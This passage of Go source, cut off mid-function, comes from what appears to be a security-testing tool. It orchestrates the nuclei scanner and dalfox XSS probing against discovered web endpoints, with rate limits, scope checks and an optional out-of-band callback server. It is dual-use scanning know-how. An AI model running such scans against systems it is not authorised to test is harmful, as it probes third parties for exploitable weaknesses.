// Package external runs the installed external scanners (nuclei,
// dalfox) as a hunt phase and turns their findings into candidates.
// A scanner that is not installed is a skip with a reason, never a
// hunt failure — the hunt must not fail because a tool is missing.
// Nuclei runs in every hunt (its bundled templates are read-only
// GET checks); dalfox sends XSS probes, so it runs only when
// payloads are armed. Both emit tool_start/tool_done events, so
// the TUI tools window shows argv + exit.
package external

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"time"

	"shikari/core"
	"shikari/core/events"
	"shikari/core/provision"
	"shikari/core/strategy"
	"shikari/core/toolwatch"
	"shikari/discovery"
	"shikari/tools"
)

// templatesEnv is the override for the bundled nuclei templates dir.
const templatesEnv = "SHIKARI_TEMPLATES_DIR"

// nucleiTimeout bounds one nuclei run; dalfoxTimeout bounds one URL.
const (
	nucleiTimeout = 5 * time.Minute
	dalfoxTimeout = 75 * time.Second // lane E: curated payloads + skip-discovery finish in seconds on a reflecting lab URL (measured 1.7-2.2s)
	// dalfoxTotalBudget bounds the whole dalfox lane across URLs.
	dalfoxTotalBudget = 300 * time.Second
	nucleiPerReq      = "10" // seconds per request inside nuclei
	dalfoxPerReq      = "10" // seconds per request inside dalfox
	maxDalfoxURLs     = 5
	// Lane J2: benign reflection pre-flight pool. Scan budget
	// stays maxDalfoxURLs qualifying URLs; the pool is wider
	// so a reflecting shape past inventory position 5 (800
	// endpoints / 67 param in the 0.144 run) is not starved.
	maxDalfoxPreflightURLs = 25
)

// recordExternalToolRun is the session-book runner tee for the
// direct nuclei/dalfox modules (remaining-D): exact argv, exit,
// duration and stdout/stderr excerpts into toolruns.jsonl via
// core.RecordToolRun, redacted at capture (header-shaped argv
// values never reach disk). Fail-open no-op when capture is off.
// Subprocess-internal HTTP stays honestly unarchived: this records
// the tool run, it does not invent exchanges for it.
func recordExternalToolRun(tool string, argv []string, exit int, ms int64, stdout, stderr []byte, errStr string) {
	// Integration: same journal contract as every choke point
	// (explicit status/reason, degraded-empty, suppression).
	core.JournalToolRun(tool, argv, exit, ms, stdout, stderr, errStr)
}

// recordNucleiFinalRun journals the FINAL nuclei attempt once its
// outcome is proven. Nuclei runs -silent with findings in the -o
// file, so stdout is empty by design: a clean exit whose output
// file was read and parsed (parsed = records in that file, 0 =
// proven clean) plus the ledger-shard evidence records done via
// JournalToolRunParsed, never degraded-empty. Any errStr
// (timeout, unreadable output, failure; parsed=-1 unproven)
// keeps its honest classification and never reads as clean.
func recordNucleiFinalRun(argv []string, exit int, ms int64, stdout, stderr []byte, errStr string, parsed int, evidence string) {
	core.JournalToolRunParsed("nuclei", argv, exit, ms, stdout, stderr, errStr, &parsed, evidence)
}

// journalSkipNote journals a decide-not-to-run decision and
// returns the note unchanged for the caller's summary string.
// One decision = one journal record (deduped in core).
func journalSkipNote(tool, note string) string {
	core.RecordToolSkipClassified(tool, note)
	return note
}

// ResolveTemplatesDir finds the bundled nuclei templates dir
// (tools/nuclei-templates). Order: $SHIKARI_TEMPLATES_DIR, then
// the bundle next to the running binary (the shipped dist
// layout), then tools/nuclei-templates found by walking up from
// the working directory (the repo layout, go.mod-gated), then
// nuclei's own canonical default dir (%USERPROFILE%\nuclei-
// templates on Windows). "" when no dir holds a template. It is
// templatesDirCandidates()[0].
//
// Fixwave lane A (P2): the exe-dir bundle used to rank BELOW the
// cwd walk-up, so running the shipped dist binary from inside
// the source repo silently selected the repo's 1-template set
// over the dist bundle's full set. The shipped bundle is the
// set that binary was built to scan, so it wins; the walk-up
// still beats the home dir, which keeps `go test` in the repo
// (test binary in a temp dir, no exe bundle) on the repo set.
func ResolveTemplatesDir() string {
	cands := templatesDirCandidates()
	if len(cands) == 0 {
		return ""
	}
	return cands[0]
}

// templatesDirCandidates returns every templates-dir candidate
// that holds at least one template file, in the same priority
// order ResolveTemplatesDir uses (env override alone when set,
// else exe-dir bundle, repo walk-up, home dir). A candidate
// counts when it holds a template at any depth
// (dirHasTemplateFiles), not just at the top level
// (hasTemplates): the canonical home dir and the shipped bundle
// both keep their templates under http/ (and other) subdirs, so
// a top-level-only check would wrongly reject them as candidates
// for a strategy subdir run. The walk-up keeps the go.mod gate
// (a stray full checkout without go.mod is still refused).
func templatesDirCandidates() []string {
	var walkUp []string
	if wd, err := os.Getwd(); err == nil {
		dir := wd
		for {
			// Only a Go module root counts: the bundled templates live
			// under the SHIKARI repo (<repo>/tools/nuclei-templates).
			// Without the go.mod gate the walk-up finds a stray full
			// checkout (e.g. D:\tools\nuclei-templates, 14,745 files)
			// when run from a temp dir, and nuclei then loads all of
			// them - TestHuntResume hit the 5m ctx twice (600s) for a
			// 1-template scan (plan/84). The shipped dist is covered
			// by the exe-dir candidates below, not by this walk-up.
			if _, err := os.Stat(filepath.Join(dir, "go.mod")); err == nil {
				walkUp = append(walkUp, filepath.Join(dir, "tools", "nuclei-templates"))
			}
			parent := filepath.Dir(dir)
			if parent == dir {
				break
			}
			dir = parent
		}
	}
	var exeDirs []string
	if exe, err := os.Executable(); err == nil {
		exeDirs = []string{
			filepath.Join(filepath.Dir(exe), "tools", "nuclei-templates"),
			filepath.Join(filepath.Dir(exe), "..", "tools", "nuclei-templates"),
		}
	}
	// Gap-fix (P1, tools-install 7.1): LOWEST-priority fallback
	// - nuclei's canonical default templates dir, maintained by
	// `nuclei -update-templates` (14,817 files on this laptop,
	// template-set v10.5.3, vs the 1-template bundled dir that
	// made the R6 hunt fail with "no templates provided for
	// scan" once -severity critical,high filtered the single
	// low template out). This is a DELIBERATE fallback, not a
	// walk-up hit: the dir is the user-maintained nuclei set,
	// so it cannot surprise a run with a stray full checkout -
	// the go.mod-gated walk-up above still refuses those
	// (TestHuntResume 5m-ctx, plan/84). It is consulted last,
	// so an explicit $SHIKARI_TEMPLATES_DIR, a shipped dist
	// bundle, or a repo checkout all still win over it.
	home := ""
	if h, err := os.UserHomeDir(); err == nil {
		home = filepath.Join(h, "nuclei-templates")
	}
	// Hunt-next5: the pinned provision cache (`shikari
	// provision fetch --yes`, SHA-256 verified) was missing
	// from this candidate list, so the legacy nuclei runner
	// said "no templates" even after the user consented and
	// fetched them; only multiflow shard flows saw the cache.
	// It ranks with the exe bundle (both are the set this
	// binary was built to scan), ahead of the repo walk-up.
	if pr := provision.TemplatesRoot(); pr != "" {
		exeDirs = append(exeDirs, pr)
	}
	return orderTemplatesDirCandidates(strings.TrimSpace(os.Getenv(templatesEnv)), exeDirs, walkUp, home)
}

// orderTemplatesDirCandidates applies the candidate priority:
// env override alone when it holds templates, else exe-dir
// bundle, then cwd walk-up, then home dir. Candidates without
// template files and duplicates are dropped.
func orderTemplatesDirCandidates(envDir string, exeDirs, walkUpDirs []string, homeDir string) []string {
	if envDir != "" && dirHasTemplateFiles(envDir) {
		return []string{envDir}
	}
	var out []string
	add := func(cand string) {
		if cand == "" || !dirHasTemplateFiles(cand) {
			return
		}
		for _, e := range out {
			if e == cand {
				return
			}
		}
		out = append(out, cand)
	}
	for _, cand := range exeDirs {
		add(cand)
	}
	for _, cand := range walkUpDirs {
		add(cand)
	}
	add(homeDir)
	return out
}

func hasTemplates(dir string) bool {
	ents, err := os.ReadDir(dir)
	if err != nil {
		return false
	}
	for _, e := range ents {
		if !e.IsDir() && (strings.HasSuffix(e.Name(), ".yaml") || strings.HasSuffix(e.Name(), ".yml")) {
			return true
		}
	}
	return false
}

// dirHasTemplateFiles reports whether dir holds at least one nuclei
// template file (.yaml/.yml) at any depth. Unlike hasTemplates
// (top-level only, the ResolveTemplatesDir gate), this is the
// content check for a strategy subdir: a subdir that exists but
// holds no templates must not be selected as -t, or nuclei fails
// with "no templates provided for scan". The walk stops at the
// first template found, so rejecting an empty dir is cheap.
func dirHasTemplateFiles(dir string) bool {
	ents, err := os.ReadDir(dir)
	if err != nil {
		return false
	}
	for _, e := range ents {
		if e.IsDir() {
			if dirHasTemplateFiles(filepath.Join(dir, e.Name())) {
				return true
			}
			continue
		}
		name := strings.ToLower(e.Name())
		if strings.HasSuffix(name, ".yaml") || strings.HasSuffix(name, ".yml") {
			return true
		}
	}
	return false
}

// FindTemplate returns the template file in dir whose `id:` line
// equals id. A line scan, no YAML dependency (stdlib only).
func FindTemplate(dir, id string) (string, error) {
	ents, err := os.ReadDir(dir)
	if err != nil {
		return "", fmt.Errorf("cannot read templates dir %s: %w", dir, err)
	}
	for _, e := range ents {
		if e.IsDir() || (!strings.HasSuffix(e.Name(), ".yaml") && !strings.HasSuffix(e.Name(), ".yml")) {
			continue
		}
		p := filepath.Join(dir, e.Name())
		data, err := os.ReadFile(p)
		if err != nil {
			continue
		}
		for _, line := range strings.Split(string(data), "\n") {
			line = strings.TrimSpace(line)
			if strings.HasPrefix(line, "id:") && strings.TrimSpace(strings.TrimPrefix(line, "id:")) == id {
				return p, nil
			}
		}
	}
	return "", fmt.Errorf("template %q not found in %s", id, dir)
}

// inventoryRoots returns the sorted unique scheme://host roots of
// the inventory's non-static endpoints. Nuclei templates append
// their path to the target URL, so they need roots, not full
// inventory URLs (a full URL would put /.git/HEAD under
// /api/search/.git/HEAD).
func inventoryRoots(inv discovery.Inventory) []string {
	seen := map[string]bool{}
	var roots []string
	for _, ep := range inv.Endpoints {
		if ep.Kind == "static" || ep.URL == "" {
			continue
		}
		u, err := url.Parse(ep.URL)
		if err != nil || u.Scheme == "" || u.Host == "" {
			continue
		}
		root := u.Scheme + "://" + u.Host
		if !seen[root] {
			seen[root] = true
			roots = append(roots, root)
		}
	}
	// Tools-run lane D: http+https roots for one host are one
	// target; https wins (nuclei -u picked http:// root first
	// by sort order and minted findings on http URLs).
	// NEXT126: the fold was hostname-only/port-blind --
	// https://127.0.0.1:8443/ folded away the WordPress CMS
	// root http://127.0.0.1:18081/, a different service on a
	// different port. Fold only the default-port pair
	// (http://host into https://host, or same explicit port);
	// a non-default http port is its own root.
	{
		httpsHosts := map[string]bool{}
		httpsHostPorts := map[string]bool{}
		for _, r := range roots {
			if u, err := url.Parse(r); err == nil && u.Scheme == "https" {
				httpsHosts[strings.ToLower(u.Hostname())] = true
				httpsHostPorts[strings.ToLower(u.Host)] = true
			}
		}
		var kept []string
		for _, r := range roots {
			if u, err := url.Parse(r); err == nil && u.Scheme == "http" &&
				((u.Port() == "" && httpsHosts[strings.ToLower(u.Hostname())]) ||
					httpsHostPorts[strings.ToLower(u.Host)]) {
				continue
			}
			kept = append(kept, r)
		}
		roots = kept
	}
	sort.Strings(roots)
	return roots
}

// paramURLs returns up to max inventory URLs that carry query
// params (dalfox's input). A row whose URL has no query gets its
// first param appended with a benign marker value — dalfox replaces
// the value with its own payloads anyway.
func paramURLs(inv discovery.Inventory, max int) []string {
	var out []string
	for _, ep := range inv.Endpoints {
		// Tools-run lane D: static assets (/_next/image?url=...)
		// are not XSS surfaces; dalfox burned a 240s timeout on
		// one. Kind can miss them, path check cannot.
		if len(out) >= max || ep.Kind == "static" || discovery.IsStaticAsset(ep.Path) || strings.HasPrefix(ep.Path, "/_next/image") || strings.HasPrefix(ep.Path, "/_next/static/") || len(ep.Params) == 0 || ep.URL == "" {
			continue
		}
		u := ep.URL
		// Lane J1: merged params (x8/arjun discoveries live
		// in ep.Params, not in the URL query) must ride the
		// dalfox input URL or the param feed never reaches
		// the scan. Existing query values are preserved.
		if pu, perr := url.Parse(u); perr == nil {
			q := pu.Query()
			for _, p := range ep.Params {
				if p != "" && q.Get(p) == "" {
					q.Set(p, "shikari")
				}
			}
			pu.RawQuery = q.Encode()
			u = pu.String()
		} else if !strings.Contains(u, "?") {
			u = u + "?" + ep.Params[0] + "=shikari"
		}
		out = append(out, u)
	}
	return out
}

// nucleiHit is one line of nuclei's -jsonl output. The template id
// field is "template-id" (hyphenated) in nuclei v3 — "templateID"
// does not match and silently drops every finding.
type nucleiHit struct {
	TemplateID string `json:"template-id"`
	Info       struct {
		Name           string `json:"name"`
		Severity       string `json:"severity"`
		Classification struct {
			CWEID []string `json:"cwe-id"`
		} `json:"classification"`
	} `json:"info"`
	MatchedAt string `json:"matched-at"`
	// Integration: matcher evidence for the validate gate.
	// nuclei names the matcher that fired and the template file;
	// the matcher COUNT + condition come from that template
	// (nuclei_matchers.go), never guessed from the hit alone.
	MatcherName  string `json:"matcher-name"`
	TemplatePath string `json:"template-path"`
}

// mapNucleiSeverity maps a nuclei severity to a SHIKARI severity.
func mapNucleiSeverity(s string) string {
	switch strings.ToLower(strings.TrimSpace(s)) {
	case "low":
		return "Low"
	case "medium":
		return "Medium"
	case "high":
		return "High"
	case "critical":
		return "Critical"
	default:
		return "Info"
	}
}

// owaspForCWE maps a CWE to its OWASP Top 10 2021 category (the
// mapping is an approximation; the template id in the Proof is the
// authority). Unknown CWEs default to A05 (misconfiguration).
func owaspForCWE(cwe string) string {
	num := strings.TrimPrefix(strings.TrimSpace(cwe), "CWE-")
	switch num {
	case "200", "209", "215", "359", "22", "352", "862", "863", "601":
		return "A01"
	case "79", "89", "116":
		return "A03"
	case "400":
		return "A04"
	case "611", "73", "1188":
		return "A05"
	case "798", "307", "521":
		return "A07"
	case "434", "502", "94":
		return "A08"
	case "918":
		return "A10"
	default:
		return "A05"
	}
}

// RunNuclei runs nuclei with the bundled templates against the
// inventory's host roots and returns its findings as candidates.
// skip is non-empty when the run did not happen (missing binary,
// no templates, no URLs); err is non-nil only when the run itself
// failed. header is the full "Name: value" header for every
// request ("" = none).
func RunNuclei(inv discovery.Inventory, header string) ([]core.Candidate, string, error) {
	return RunNucleiOpts(inv, header, core.RunOptions{})
}

// RunNucleiOpts is RunNuclei with a plumbed-through run-options
// value (cred-lane Batch 6): aggressive mode runs the full
// template set with an explicit all-severities selection and a
// longer timeout (the default already points at the full bundled
// template dir; aggressive makes the full-set choice explicit in
// the argv so a future fast default cannot silently narrow it).
// The run stays Read-class (detection templates only) and
// scope-guarded by the caller.
func RunNucleiOpts(inv discovery.Inventory, header string, opts core.RunOptions) ([]core.Candidate, string, error) {
	return runNuclei(inv, header, opts, nil)
}

// RunNucleiStrategy is RunNucleiOpts with a Brain v2 strategy
// (Phase B): the argv is built from the selected strategy's
// Picks (template-set, severity, tags, input-source) instead of
// the fixed baseline. A nil strat runs the baseline argv
// (identical to RunNucleiOpts). The strategy never changes the
// run class (detection templates only) or the scope guard.
func RunNucleiStrategy(inv discovery.Inventory, header string, opts core.RunOptions, strat *strategy.Strategy) ([]core.Candidate, string, error) {
	return runNuclei(inv, header, opts, strat)
}

// nucleiArgv builds the nuclei argv. strat == nil means the
// fixed baseline argv (old behaviour, byte-for-byte). A non-nil
// strat maps the strategy's Picks to argv (only profile-defined
// fragments are ever emitted):
//   - template-set: S95 (or missing) -> -t <tdir> (whole dir);
//     S96/S97/S98 -> -t <tdir>/<subdir> (cves/,
//     misconfiguration/, vulnerabilities/), resolved against the
//     templates dir (also tries <tdir>/http/<subdir>); falls
//     back to the whole tdir when the subdir does not exist.
//   - severity: sev-critical/high/medium/low -> -severity <v>.
//     The strategy's severity wins over the aggressive
//     all-severities selection (two -severity flags would
//     conflict), so the aggressive append is skipped when a
//     strategy is present.
//   - tags: tag-cve/misconfig/exposure -> -tags <v>.
//   - input-source: S66 -> -l <targets> (current); S67 -> -l
//     <targets> (the inventory carries no URL provenance, so
//     the archive-vs-live distinction is not observable at the
//     runner level — documented limitation, Phase C); S77 ->
//     -u <first root> (single URL).
//   - timing: no argv (the runner does not change pacing for
//     nuclei in Phase B; the pacing is recorded in the audit
//     only).
//
// nucleiArgv builds the nuclei argv. strat == nil means the
// fixed baseline argv (old behaviour, byte-for-byte). A non-nil
// strat maps the strategy's Picks to argv (only profile-defined
// fragments are ever emitted):
//   - template-set: S95 (or missing) -> -t <tdir> (whole dir);
//     S96/S97/S98 -> -t <resolved subdir> (cves/,
//     misconfiguration/, vulnerabilities/), resolved against the
//     templates-dir candidates in priority order (also tries
//     <cand>/http/<subdir>); the subdir must hold at least one
//     template file, else the whole tdir is used - an existing
//     but empty subdir is never selected as -t.
//   - severity: sev-critical/high/medium/low -> -severity <v>.
//     The strategy's severity wins over the aggressive
//     all-severities selection (two -severity flags would
//     conflict), so the aggressive append is skipped when a
//     strategy is present.
//   - tags: tag-cve/misconfig/exposure -> -tags <v>.
//   - input-source: S66 -> -l <targets> (current); S67 -> -l
//     <targets> (the inventory carries no URL provenance, so
//     the archive-vs-live distinction is not observable at the
//     runner level - documented limitation, Phase C); S77 ->
//     -u <first root> (single URL).
//   - timing: no argv (the runner does not change pacing for
//     nuclei in Phase B; the pacing is recorded in the audit
//     only).
//
// tdirs is the ordered templates-dir candidate list
// (templatesDirCandidates); tdirs[0] is the whole-dir fallback.
// The caller guarantees len(tdirs) > 0 (runNuclei returns a skip
// otherwise); an empty list yields an empty -t value, never a
// panic.
// nucleiRunParams carries the lane-B run-time dials: the granted
// subprocess rate (aggregate budget, never the hardcoded 5 when the
// scope cap is stricter or lanes share), an optional ledger shard
// list file replacing the whole-dir -t, and an optional interactsh
// server enabling the blind lane (empty = -no-interactsh).
type nucleiRunParams struct {
	Rate             int
	TemplateList     string
	InteractshServer string
}

func nucleiArgv(path string, tdirs []string, targets, outFile, header string, opts core.RunOptions, strat *strategy.Strategy, roots []string) []string {
	return nucleiArgvEx(path, tdirs, targets, outFile, header, opts, strat, roots, nucleiRunParams{Rate: 5})
}

func nucleiArgvEx(path string, tdirs []string, targets, outFile, header string, opts core.RunOptions, strat *strategy.Strategy, roots []string, params nucleiRunParams) []string {
	argv := []string{path}
	tdirArg := ""
	if len(tdirs) > 0 {
		tdirArg = tdirs[0]
	}
	if strat != nil {
		if sub := nucleiTemplateSubdir(strat.Picks["template-set"]); sub != "" {
			if resolved := resolveNucleiTemplateSubdir(tdirs, sub); resolved != "" {
				tdirArg = resolved
			}
		}
	}
	if params.TemplateList != "" {
		tdirArg = params.TemplateList // lane B ledger shard
	}
	argv = append(argv, "-t", tdirArg)
	if strat != nil && strat.Picks["input-source"] == "S77" && len(roots) > 0 {
		argv = append(argv, "-u", roots[0])
	} else {
		argv = append(argv, "-l", targets)
	}
	rate := params.Rate
	if rate < 1 {
		rate = 5
	}
	argv = append(argv, "-jsonl", "-o", outFile,
		"-silent", "-nc", "-disable-update-check")
	if params.InteractshServer != "" {
		// Lane B blind lane (opt-in + interactsh OAST only):
		// blind templates call back to the operator's server.
		argv = append(argv, "-iserver", params.InteractshServer)
	} else {
		argv = append(argv, "-no-interactsh")
	}
	argv = append(argv, "-timeout", nucleiPerReq,
		// Wave2-R politeness + lane B aggregate budget: nuclei
		// defaults to 150 req/sec; the granted lease rate is the
		// scope cap slice this lane reserved, never above it.
		"-rate-limit", fmt.Sprint(rate),
		// phase374: intrusive template classes never run in the
		// default detection lane; concurrency bounded too.
		"-etags", nucleiExcludeTagsCSV,
		"-c", "10", "-bs", "10",
		// batch10 lab: -or/-ot omit request/response+template
		// (auth material in raw pairs); curl-command carried no
		// -H token with -or. -ept excludes headless/code/js/file
		// protocol templates; retries vendor 1 -> 0.
		"-or", "-ot", "-retries", "0",
		"-ept", nucleiExcludeProtocolsCSV)
	if strat != nil {
		if sev := nucleiSeverity(strat.Picks["severity"]); sev != "" {
			argv = append(argv, "-severity", sev)
		}
		if tag := nucleiTag(strat.Picks["tags"]); tag != "" {
			argv = append(argv, "-tags", tag)
		}
	} else if opts.NucleiFull() {
		// Batch 6: aggressive runs the full template set with an
		// explicit all-severities selection (normal runs keep the
		// existing argv byte-for-byte).
		argv = append(argv, "-severity", "critical,high,medium,low,info")
	}
	if strings.TrimSpace(header) != "" {
		argv = append(argv, "-H", header)
	}
	return argv
}

// nucleiTemplateSubdir maps a template-set pick to its subdir
// (the profile's fragment, relative to the templates dir).
func nucleiTemplateSubdir(v string) string {
	switch v {
	case "S96":
		return "cves"
	case "S97":
		return "misconfiguration"
	case "S98":
		return "vulnerabilities"
	default:
		return ""
	}
}

// resolveNucleiTemplateSubdir resolves a template subdir against
// the templates dir (<tdir>/<sub>, then <tdir>/http/<sub> —
// the upstream layout), or "" when neither exists.
// resolveNucleiTemplateSubdir resolves a template subdir against
// the templates-dir candidates (<cand>/<sub>, then
// <cand>/http/<sub> - the upstream layout), in candidate priority
// order. It returns "" when no candidate holds a NON-EMPTY subdir:
// a subdir that exists but holds no template files must never be
// selected as -t, or nuclei fails with "no templates provided for
// scan" (dry-run 2026-12-03: the dist bundle's http/misconfiguration
// resolved yet the run FTL'd). The caller falls back to the whole
// templates dir when this returns "".
func resolveNucleiTemplateSubdir(tdirs []string, sub string) string {
	for _, tdir := range tdirs {
		for _, c := range []string{
			filepath.Join(tdir, sub),
			filepath.Join(tdir, "http", sub),
		} {
			if fi, err := os.Stat(c); err == nil && fi.IsDir() && dirHasTemplateFiles(c) {
				return c
			}
		}
	}
	return ""
}

// nucleiSeverity maps a severity pick to its nuclei value.
func nucleiSeverity(v string) string {
	switch v {
	case "sev-critical":
		return "critical"
	case "sev-high":
		return "high"
	case "sev-medium":
		return "medium"
	case "sev-low":
		return "low"
	case "sev-critical-high":
		// laneB relax ladder: widened severity, never a
		// strategy pick of its own.
		return "critical,high"
	default:
		return ""
	}
}

// nucleiTag maps a tags pick to its nuclei value.
func nucleiTag(v string) string {
	switch v {
	case "tag-cve":
		return "cve"
	case "tag-misconfig":
		return "misconfig"
	case "tag-exposure":
		return "exposure"
	default:
		return ""
	}
}

// runNuclei is the shared nuclei runner: it resolves the binary and
// the templates-dir candidates, builds the argv (nucleiArgv), runs
// nuclei, and turns JSONL findings into candidates.
//
// Strategy runs retry on nuclei's "no templates provided for scan"
// FTL: the strategy's -severity/-tags filters can zero out the
// resolved template set (dry-run 2026-12-03: S97 + sev-low +
// tag-cve against the dist bundle's http/misconfiguration FTL'd in
// 1.4s). Fixwave lane A: the ledger shard is prefiltered to
// templates runnable under these filters and preflight relaxes
// tags/severity before nuclei ever runs, so the FTL should not
// happen; the retry remains as belt-and-braces for any exclusion
// the head-parse cannot see. Attempt 2 drops -tags, attempt 3
// drops -severity too, attempt 4 drops the shard itself for the
// whole selected dir (its http/ subdir when present) with both
// filters gone. At most 4 attempts ever run, and only after an
// FTL that otherwise yields zero findings. Any other failure
// (timeout, other exit)
// returns at once, unretried. Each attempt writes its own -o file
// and emits its own tool_start/tool_done events, so the trail shows
// exactly what relaxed when. The argv of the attempt whose result
// is returned is recorded on strat.ExecutedArgv (audit honesty).
// countNucleiTemplates counts template files under dirs (capped
// walk) so a 1-template bundled set is never reported as a full scan.
func countNucleiTemplates(dirs []string) int {
	n := 0
	for _, d := range dirs {
		_ = filepath.Walk(d, func(p string, info os.FileInfo, err error) error {
			if err == nil && !info.IsDir() && (strings.HasSuffix(p, ".yaml") || strings.HasSuffix(p, ".yml")) {
				n++
			}
			if n > 20000 {
				return filepath.SkipAll
			}
			return nil
		})
	}
	return n
}

// RunNucleiScoped is RunNucleiOpts with scope threaded through
// (batch10): targets and matched-at are scope-checked.
func RunNucleiScoped(inv discovery.Inventory, header string, opts core.RunOptions, strat *strategy.Strategy, s *core.Scope) ([]core.Candidate, string, error) {
	return runNucleiScope(inv, header, opts, strat, s)
}

// nucleiShardInfo carries one shard's coverage accounting back
// to the loop so the coverage_cap record can report CUMULATIVE
// dispatched templates across shards (laneB: RecordCap dedup is
// first-wins, so per-shard recording froze sampled at shard 1).
type nucleiShardInfo struct {
	dispatched int
	raw        int
	runnable   int
	reasons    map[string]int
}

// nucleiLoopBudget is the remaining lane budget for the next
// shard. The lane budget is NucleiTimeout total; each shard is
// priced and context-bounded by what remains, so shards split
// the budget instead of each claiming a full timeout. A shard
// starting with under a minute left cannot load templates and
// dispatch honestly, so the loop stops there.
func nucleiLoopBudget(elapsed, timeout time.Duration) (time.Duration, bool) {
	remaining := timeout - elapsed
	if remaining < time.Minute {
		return remaining, false
	}
	return remaining, true
}

// runNucleiScope loops ledger shards within the nuclei time
// budget (tools-run lane D): one narrow shard finishing in
// seconds must not end the lane while runnable templates and
// budget remain. Stops on error/fatal skip, cycle completion
// (done>=total), shard cap, or budget exhaustion. Candidates
// dedup by title+URL across shards.
//
// laneB 20261222: the old loop was dead by construction - a
// shard priced at safety 0.75 of a 300s timeout dispatches
// ~210-225s, then `elapsed > timeout/2` broke the loop, so
// exactly one shard ever ran (0.149: 24 templates, 180s, done).
// A coverage-warning note returned WITH a completed shard was
// also treated as a fatal skip. Now each shard is priced by
// the REMAINING budget at safety 0.5, warning notes do not stop
// the loop, and sampled coverage accumulates across shards.
func runNucleiScope(inv discovery.Inventory, header string, opts core.RunOptions, strat *strategy.Strategy, s *core.Scope) ([]core.Candidate, string, error) {
	start := time.Now()
	var all []core.Candidate
	seen := map[string]bool{}
	dispatched := 0
	var info nucleiShardInfo
	lastNote := ""
	for shard := 0; shard < 8; shard++ {
		budget, ok := nucleiLoopBudget(time.Since(start), opts.NucleiTimeout())
		if shard > 0 && !ok {
			break
		}
		if budget <= 0 {
			budget = opts.NucleiTimeout()
		}
		cands, skip, err, done, total, inf := runNucleiScopeOnce(inv, header, opts, strat, s, budget)
		if inf.raw > 0 {
			info = inf
			dispatched += inf.dispatched
		}
		if err != nil {
			if shard == 0 {
				return cands, skip, err
			}
			break
		}
		if skip != "" && total == 0 {
			// Fatal skip (not installed / no targets / empty
			// filter universe): no shard ran, do not retry.
			if shard == 0 {
				return cands, skip, nil
			}
			break
		}
		if skip != "" {
			lastNote = skip // coverage warning with a ran shard
		}
		for _, c := range cands {
			key := c.Title + "|" + c.URL
			if !seen[key] {
				seen[key] = true
				all = append(all, c)
			}
		}
		if total > 0 && done >= total {
			break // cycle complete; next cycle is a later run
		}
	}
	if info.raw > 0 {
		events.RecordCap("nuclei-templates", info.runnable, info.raw, dispatched,
			"filtered: "+nucleiReasonBreakdown(info.reasons))
	}
	return all, lastNote, nil
}

func runNuclei(inv discovery.Inventory, header string, opts core.RunOptions, strat *strategy.Strategy) ([]core.Candidate, string, error) {
	return runNucleiScope(inv, header, opts, strat, nil)
}

// nucleiSelectedTemplateDir mirrors nucleiArgv's -t dir choice
// (strategy subdir when it resolves non-empty, else tdirs[0]) so
// the ledger enumerates exactly the dir nuclei would have scanned.
func nucleiSelectedTemplateDir(tdirs []string, strat *strategy.Strategy) string {
	if len(tdirs) == 0 {
		return ""
	}
	if strat != nil {
		if sub := nucleiTemplateSubdir(strat.Picks["template-set"]); sub != "" {
			if resolved := resolveNucleiTemplateSubdir(tdirs, sub); resolved != "" {
				return resolved
			}
		}
	}
	return tdirs[0]
}

func runNucleiScopeOnce(inv discovery.Inventory, header string, opts core.RunOptions, strat *strategy.Strategy, s *core.Scope, budget time.Duration) ([]core.Candidate, string, error, int, int, nucleiShardInfo) {
	if budget <= 0 {
		budget = opts.NucleiTimeout()
	}
	path, _, ok := tools.Resolve("nuclei")
	if !ok {
		return nil, journalSkipNote("nuclei", "nuclei not installed - run `shikari tools install nuclei`"), nil, 0, 0, nucleiShardInfo{}
	}
	tdirs := templatesDirCandidates()
	if len(tdirs) == 0 {
		return nil, journalSkipNote("nuclei", "no nuclei templates found - run `shikari provision fetch --yes` (consent, pinned SHA-256) or set $SHIKARI_TEMPLATES_DIR"), nil, 0, 0, nucleiShardInfo{}
	}
	roots := NucleiTargetsScoped(inv, s) // wave9 roots+endpoints, batch10 scope-filtered
	if len(roots) == 0 {
		return nil, journalSkipNote("nuclei", "no non-static URLs in inventory"), nil, 0, 0, nucleiShardInfo{}
	}
	tmp, err := os.MkdirTemp("", "shikari-nuclei-*")
	if err != nil {
		return nil, "", fmt.Errorf("nuclei: cannot make temp dir: %w", err), 0, 0, nucleiShardInfo{}
	}
	defer os.RemoveAll(tmp)
	targets := filepath.Join(tmp, "targets.txt")
	if err := os.WriteFile(targets, []byte(strings.Join(roots, "\n")+"\n"), 0o644); err != nil {
		return nil, "", fmt.Errorf("nuclei: cannot write targets: %w", err), 0, 0, nucleiShardInfo{}
	}
	outFile := filepath.Join(tmp, "nuclei.jsonl")
	// Lane B: reserve this lane's slice of the aggregate per-host
	// budget BEFORE building argv, so -rate-limit is the granted
	// rate (scope cap, shared with parallel lanes + core client).
	scopeRate := 5
	if s != nil {
		scopeRate = opts.EffectiveRateLimit(s.RateLimitPerSec)
	}
	// Flow execution routing: nuclei bypasses the argv-lease
	// choke point, so it consults the plan directly. No plan
	// (flag off) allows, exactly as before.
	if gateErr := core.FlowExecutionGate("nuclei"); gateErr != nil {
		return nil, journalSkipNote("nuclei", "nuclei skipped: "+gateErr.Error()), nil, 0, 0, nucleiShardInfo{}
	}
	hosts := core.HostsFromURLs(roots)
	leaseCtx, leaseCancel := context.WithTimeout(core.HuntContext(), 2*time.Minute)
	lease, leaseErr := core.AcquireSubprocessRate(leaseCtx, hosts, scopeRate, scopeRate)
	leaseCancel()
	if leaseErr != nil {
		return nil, journalSkipNote("nuclei", "nuclei skipped: "+leaseErr.Error()), nil, 0, 0, nucleiShardInfo{}
	}
	defer lease.Release()
	blindServer, blindNote := nucleiBlindServer(s)
	// Lane B ledger: dispatch the next coverage shard of the
	// SELECTED template dir; degrade to whole-dir with the reason
	// recorded when the ledger is unavailable.
	selectedDir := nucleiSelectedTemplateDir(tdirs, strat)
	params := nucleiRunParams{Rate: lease.Rate, InteractshServer: blindServer}
	var ledger *nucleiLedger
	ledgerNote := ""
	// Fixwave lane A preflight: plan the shard under the exact
	// argv filters. Zero runnable templates expands the filter
	// (drop -tags, then -severity too - the same relaxation the
	// FTL retry used to do after the fact) and replans; nuclei
	// is never handed an empty set. If even the fully relaxed
	// filter matches nothing in the selected dir, skip with the
	// dir, its raw template count and the filter named.
	argvStrat := strat
	baseFilter := nucleiTemplateFilterFor(strat, opts)
	type planVariant struct {
		filter nucleiTemplateFilter
